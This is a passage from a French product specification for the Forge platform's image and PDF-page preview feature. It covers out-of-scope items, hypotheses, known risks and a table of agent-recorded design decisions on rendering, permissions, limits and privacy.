- L'**audio** et la **vidéo** (Q1). Forge n'accepte aucun fichier audio ou vidéo (004, FR-15) : sans transcription, ils ne seraient ni cherchés ni cités, et une transcription demanderait un modèle local de plus, à télécharger avec l'accord de l'utilisateur, ou un envoi chez un fournisseur (D11). **Règles à garder** pour une spec suivante : fichier contrôlé au dépôt comme les autres ; tout décodage ou conversion dans le processus de lecture isolé ; jamais de lecture automatique ; commandes au clavier ; sous-titres ou transcription obligatoires ; durée et taille bornées ; servi par Forge seul, avec les droits relus à chaque demande, comme les aperçus.
- Les aperçus des **documents bureautiques** (DOCX, PPTX, XLSX) et des diapositives (Q20) : il faudrait un programme de mise en page bureautique, une grosse dépendance de plus qui lit des fichiers non fiables.
- Les aperçus des **documents Drive** (Q8) ; « Ouvrir dans Drive » reste la façon de voir leur page.
- Les **images incorporées** dans un PDF ou un document bureautique, montrées une à une (figures, schémas) ; seule la page entière est montrée.
- **Surligner** le passage sur l'aperçu de sa page ; **feuilleter** toutes les pages d'un document : la page du document autour du passage est la 016.
- Les aperçus dans l'**assistant**, les **workflows**, la **liste des documents** d'une base et la **recherche directe** (FR-16).
- Montrer une image au **modèle** (lecture d'image par un modèle), décrire une image par un modèle, ou créer une image par un modèle (ADR-0002, septième amendement).
- Les images **SVG**, **GIF** et toute image animée (Q3) ; montrer un PDF ou un HTML dans la page.
- **Télécharger un aperçu** ; ouvrir une image dans un autre onglet ; zoom au-delà de l'aperçu ; rotation ou recadrage par la personne.
- Un **scan antivirus** des originaux (D15, « plus tard ») ; la suppression dans les sauvegardes (004).
- Montrer aux administrateurs la place occupée par les aperçus, séparée de celle des originaux.

## Hypothèses

- **H1** : la 014 et la 017 sont faites avant cette spec : l'historique relu, la vue des sources d'une conversation relue et les fichiers joints existent, et cette spec s'y raccroche.
- **H2** : le processus de lecture isolé de la 004 sait déjà produire une image de chaque page d'un PDF et ouvrir les images PNG, JPEG et TIFF pour la reconnaissance des caractères ; fabriquer un aperçu réutilise ce travail sans nouveau lecteur de fichiers. *Vérifiée par le plan, avec une précision* : l'enfant de lecture a déjà pypdfium2 et Pillow, mais Docling ne garde pas ses images de pages ; les aperçus sont faits par une seconde opération de l'enfant, avec les mêmes bibliothèques. Pillow devient une dépendance directe, à sa version déjà installée (ADR-0023).
- **H3** : la page d'un passage est connue pour un PDF et un TIFF (adresse « page » de la 004) ; une image PNG ou JPEG a une seule page. *Précisée par le plan* : un passage sur plusieurs pages montre sa première page.
- **H4** : sous Windows, un fichier ouvert peut résister à l'effacement ; le balayage des fichiers orphelins de la 004 le rattrape. En production (Cloud Storage), l'effacement est immédiat. *Corrigée par le plan* : les aperçus sont gardés en base (ADR-0023) et partent par cascade avec leur document ; seuls les fichiers temporaires d'une fabrication en cours touchent le disque, purgés après une heure.
- **H5** : le processus de fond reste allumé ; s'il est arrêté, les documents restent « en attente », et le rattrapage attend son redémarrage.
- **H6** : un aperçu refait par Forge dans un format d'image courant est décodé sans danger par les navigateurs à jour ; le risque qui reste est celui de toute image affichée sur le web.

## Risques connus

- **Une page montre plus que le passage** : la page entière d'un PDF montre le texte autour du passage cité. C'est pourquoi seuls ceux qui peuvent télécharger l'original la voient (FR-18), et jamais un Invité.
- **Disque** : les aperçus peuvent occuper jusqu'à 100 Mo par document et rapprochent l'organisation de son plafond, donc d'un refus de dépôt plus tôt qu'avant. Ils y sont comptés pour que le disque reste borné.
- **Lecture plus longue** : un PDF de 1 000 pages peut prendre jusqu'à 2 minutes de plus. Au-delà, des pages restent « sans aperçu ».
- **Documents anciens sans aperçu** tant que l'exploitant n'a pas lancé le rattrapage ; les originaux détruits ne seront jamais rattrapés.
- **Expérience inégale** : les documents Drive et bureautiques n'ont pas d'aperçu, les documents déposés et les fichiers joints PDF ou images en ont.
- **Image trompeuse** : une image déposée peut montrer un faux message (numéro à appeler, fausse consigne). Elle est montrée comme l'original, à ceux qui pouvaient déjà le télécharger ; son texte reconnu reste une donnée pour le modèle.
- **Attentes non couvertes** : l'audio et la vidéo, annoncés dans la feuille de route, ne viennent pas avec cette spec (Q1).

## Décisions prises par l'agent (2026-12-26)

L'utilisateur a accepté d'avance les recommandations de l'agent, le 2026-12-26 : « accepte toutes tes recommandations, ne jamais stopper pour que je valide ». Aucune question ne reste ouverte. Chaque décision peut être revue plus tard.

| N° | Décision | Raison | Écarté |
|---|---|---|---|
| Q1 | Seulement les images (PNG, JPEG, TIFF) et les pages de PDF ; audio et vidéo reportés, avec leurs règles écrites | Ce sont les seuls médias que Forge accepte déjà (004) ; l'audio et la vidéo demanderaient de nouveaux formats, une transcription (modèle à télécharger ou envoi chez un fournisseur) et un décodage de conteneurs non fiables : plus de 30 tâches | Accepter l'audio et la vidéo sans transcription (ni cherchés ni cités) ; les transcrire avec un modèle local |
| Q2 | Le navigateur ne reçoit que des aperçus refaits par Forge dans le processus de lecture isolé ; jamais l'original, jamais un PDF à afficher | Un fichier déposé est non fiable (D15) : le refaire là où il est déjà lu, sans réseau, retire les fichiers à double sens, les données cachées et les formats exotiques avant tout navigateur | Servir l'original PNG ou JPEG tel quel ; montrer le PDF dans le lecteur du navigateur ou dans un cadre isolé ; une bibliothèque de lecture de PDF dans l'interface (lecteur non fiable dans la page de Forge) ; fabriquer à la demande, hors du processus de lecture |
| Q3 | Jamais de SVG, de GIF ni d'image animée ; une liste fermée de formats d'image matricielle en sortie | Un SVG peut contenir du script et des requêtes ; une animation ne sert pas une source et gêne l'accessibilité ; la 004 n'accepte pas ces formats | Accepter le SVG dans un cadre isolé ; garder les animations |
| Q4 | Images dans la vue d'une source (`rag`, agents configurés, Analyste, conversations relues), dans une galerie sous la réponse et dans la liste des fichiers joints ; nulle part ailleurs | Ce sont les endroits où une personne vérifie une source ; les workflows ont leur propre chemin de sources et effacent leurs résultats, la liste des documents et la page entière relèvent de la 016 | Les workflows, l'assistant, la liste des documents, la recherche directe dans cette spec |
| Q5 | La galerie ne montre que les **images** citées, 8 au plus, en un bloc typé du serveur fait des seules sources vérifiées ; les pages de PDF se voient dans la vue de la source | Une vignette de page de texte n'apprend rien ; réutiliser les blocs de la 027 garde une seule règle : le serveur crée, le modèle ne peut rien imposer | Une galerie de toutes les pages citées ; une galerie construite par l'interface à partir du texte ; une galerie enregistrée |
| Q6 | Aucune nouvelle façon pour un modèle de désigner une image : seulement en citant un passage vérifié ; aucune consigne changée ; une image écrite reste du texte, même vers Forge | Pas de nouvelle surface d'injection, pas de nouvelle évaluation de qualité (025, D8) ; une adresse vers Forge écrite par un modèle pourrait viser l'image d'un autre document | Laisser le modèle citer un identifiant d'image ; accepter les images écrites qui mènent à Forge |
| Q7 | Voir un aperçu exige exactement le droit de télécharger l'original, relu à chaque image | Un aperçu montre moins que l'original : aucun droit nouveau ; une seule règle à prouver ; l'Invité, qui n'a pas l'original (009, Q5), ne voit que le passage | Montrer l'image à tout lecteur d'un passage, Invité compris ; un droit séparé « voir les images » |
| Q8 | Aucun aperçu pour les documents venus de Drive | La 006 (FR-49) ne garde aucune copie d'un fichier Drive ; « Ouvrir dans Drive » montre déjà la page avec les droits de Google ; l'essai avec le vrai Google n'est pas encore fait | Garder des aperçus des fichiers Drive, avec une vérification en direct à chaque image |
| Q9 | Aucune copie gardée par un intermédiaire ni par le navigateur ; chaque affichage redemande l'image | C'est la seule façon de relire les droits à chaque affichage ; les aperçus sont petits | Un cache privé de quelques minutes dans le navigateur |
| Q10 | Limites : 1 600 px par page, 320 px par vignette, 1 Mo par image, 100 Mo par document, 100 millions de pixels à l'origine, 2 minutes de fabrication ; un dépassement laisse la page sans aperçu, jamais le document en erreur | Lisible sur un grand écran, borné pour le disque et le processus de lecture ; aucun document qui se lit aujourd'hui ne doit échouer à cause d'un aperçu | Pas de limite ; un échec du document ; des aperçus en pleine résolution |
| Q11 | Les aperçus comptent dans le plafond de l'organisation et dans le volume personnel ; s'ils ne tiennent pas, le document est prêt sans aperçu | Le disque reste borné par une seule règle ; aucun dépôt refusé pour des aperçus pas encore faits | Ne pas les compter ; refuser le dépôt d'avance |
| Q12 | Un rattrapage lancé par l'exploitant, sans écran, pour les documents déjà lus | Les vraies bases existent déjà ; même façon de faire que les rattrapages des 007 et 011 | Attendre qu'un document soit déposé de nouveau ; un rattrapage automatique au démarrage |
| Q13 | Texte de remplacement fait par Forge (genre, page, nom), le passage comme équivalent textuel ; galerie au clavier ; aucune animation | Une description écrite par un modèle coûterait, enverrait l'image chez un fournisseur et pourrait se tromper | Une description par un modèle ; aucun texte de remplacement |
| Q14 | Aucune image n'est envoyée à un modèle, quel que soit le niveau | La confidentialité (D11) et la dépense (013) restent celles du texte ; aucune nouvelle capacité exigée des modèles | Donner l'image au modèle pour mieux répondre |
| Q15 | Aucune entrée d'audit quand on voit une image ; refus de permission journalisés comme aujourd'hui | Ouvrir une source n'est pas journalisé aujourd'hui ; une entrée par image remplirait le journal sans rien prouver de plus | Journaliser chaque image vue |
| Q16 | Toutes les données cachées de l'image d'origine sont retirées ; l'orientation est appliquée | Une photo peut porter la position, l'appareil ou un auteur, que la personne n'a pas voulu partager en déposant l'image | Garder les données de prise de vue |
| Q17 | Les documents confidentiels ont des aperçus, aux mêmes droits que leur original | Rien ne quitte la plateforme : un aperçu reste en local et n'est jamais envoyé à un modèle | Aucun aperçu pour le confidentiel |
| Q18 | Un ADR, proposé avec le plan, fixe le service des images (identifiants, absence de copie, type déclaré, isolement) et le dixième amendement de l'ADR-0002 | Règle de sécurité structurante, comme les liens de la 025 (ADR-0017) | Laisser ces règles au seul plan |
| Q19 | Pas d'aperçu dans les workflows dans cette spec | Leurs sources passent par un autre chemin et leurs résultats sont effacés à la fin ; à ajouter après usage | Les inclure maintenant (2 à 3 tâches de plus) |
| Q20 | Pas d'aperçu des documents bureautiques | Il faudrait un programme de mise en page bureautique, une grosse dépendance qui lit des fichiers non fiables | Les convertir en PDF avant d'en faire des aperçus |
